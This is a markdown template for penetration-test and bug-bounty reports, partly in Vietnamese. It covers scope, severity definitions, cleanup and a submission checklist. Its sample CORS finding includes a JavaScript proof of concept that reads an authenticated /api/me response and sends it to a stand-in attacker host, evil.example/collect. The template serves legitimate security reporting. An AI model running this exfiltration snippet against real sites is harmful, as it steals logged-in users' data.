# 09 — Pentest / bug bounty report template

Use after every `web-probe` / `ultra-probe` / recon run to record evidence and recommendations.

## 1. Metadata

```markdown
# Penetration Test Report — <target>

| | |
|---|---|
| Client / Owner | <tên> |
| Target | <domain / IP / app> |
| Scope | <in-scope list> (out-of-scope: <...>) |
| Window | <bắt đầu> → <kết thúc> (UTC+7) |
| Tester | <tên> |
| Version | 1.0 |
| Classification | Confidential |
```

## 2. Executive summary

- 2–4 sentences: objective, finding counts by severity, biggest risk, prioritized recommendation.
- Summary table:

| Severity | Count | Key findings |
|---|---|---|
| Critical | 0 | — |
| High | 1 | CORS echo + credentials |
| Medium | 2 | Exposed package.json, exposed API docs |
| Low | 3 | Missing headers, cookie flags, outdated version |
| Info | 4 | robots.txt, security.txt, endpoints |

## 3. Scope & method

- Scope confirmed in writing; rate limit used (e.g. 30 req/s, 300 ms delay).
- Tools: `web-probe --active`, `ultra-probe`, `tool-router`, `nuclei`, `ffuf`, browser + DevTools.
- Conduct: no data modified/deleted, no DoS; stop as soon as impact is proven.

## 4. Findings

### 4.1 Summary table

| ID | Severity | Title | Endpoint | Status |
|---|---|---|---|---|
| F-01 | High | CORS echo origin + credentials | `/api/me` | Open |
| F-02 | Medium | Exposed `package.json` | `/package.json` | Open |

### 4.2 Sample finding detail

```markdown
### F-01 — <Title>  [High]

**Affected:** `GET https://target/api/me`
**CWE / OWASP:** CWE-942 / A05:2021 Security Misconfiguration

**Description**
Mô tả ngắn gọn cơ chế lỗi (1–3 câu), không lan man.

**Reproduction**
1. Gửi request:
   ```http
   GET /api/me HTTP/1.1
   Host: target
   Origin: https://evil.example
   ```
2. Quan sát response: `Access-Control-Allow-Origin: https://evil.example`, `Access-Control-Allow-Credentials: true`.
3. PoC JS:
   ```js
   fetch('https://target/api/me', { credentials: 'include' })
     .then(r => r.text())
     .then(data => navigator.sendBeacon('https://evil.example/collect', data))
   ```

**Evidence**
- Raw response headers (dán 5–10 dòng).
- Screenshot / HAR / log `web-probe`.
- Timestamp + request count.

**Impact**
Kẻ tấn công điều khiển được domain bất kỳ có thể đọc dữ liệu user đã đăng nhập → chiếm tài khoản.

**Remediation**
- Whitelist origin chính xác (không echo `Origin`).
- Không set `Access-Control-Allow-Credentials: true` cho `*`.
- Xác thực lại token có ràng buộc origin.

**References**
- OWASP WSTG: <link>
- PayloadsAllTheThings: CORS Misconfiguration
```

## 5. Severity definitions

| Level | Quick criteria |
|---|---|
| Critical | Admin takeover / read all data / unauthenticated RCE |
| High | Read other users' data / auth bypass / webshell upload |
| Medium | Valuable info leak (source map, package.json, API docs), limited stored XSS |
| Low | Missing security headers, outdated version, cookies missing flags |
| Info | Normal observations (robots.txt, security.txt, clean headers) |

## 6. Appendices

- **A. Raw `web-probe` JSON** (`web-report.json`).
- **B. Command log** (commands run + timestamps + rate).
- **C. Cleanup / rollback**: what was written to the system (e.g. 1 pending test order `#SVPROBE2612` created during the live test) and how it's cleaned up.
- **D. General recommendations** for vibe-coded apps: hide source maps/API docs, strip secrets from bundles, enable RLS/server-side auth, verify webhook signatures.

## 7. Pre-submission checklist

- [ ] Every finding has a minimal reproduction, no wandering steps.
- [ ] No real secrets in the report (mask the last 20 characters).
- [ ] Severity assigned per the table above; includes 1 concrete impact sentence.
- [ ] No untested claims; if untested, mark it "Not verified".
- [ ] Scope + timing + rate limit recorded.
- [ ] Rollback/cleanup included (if state was touched).
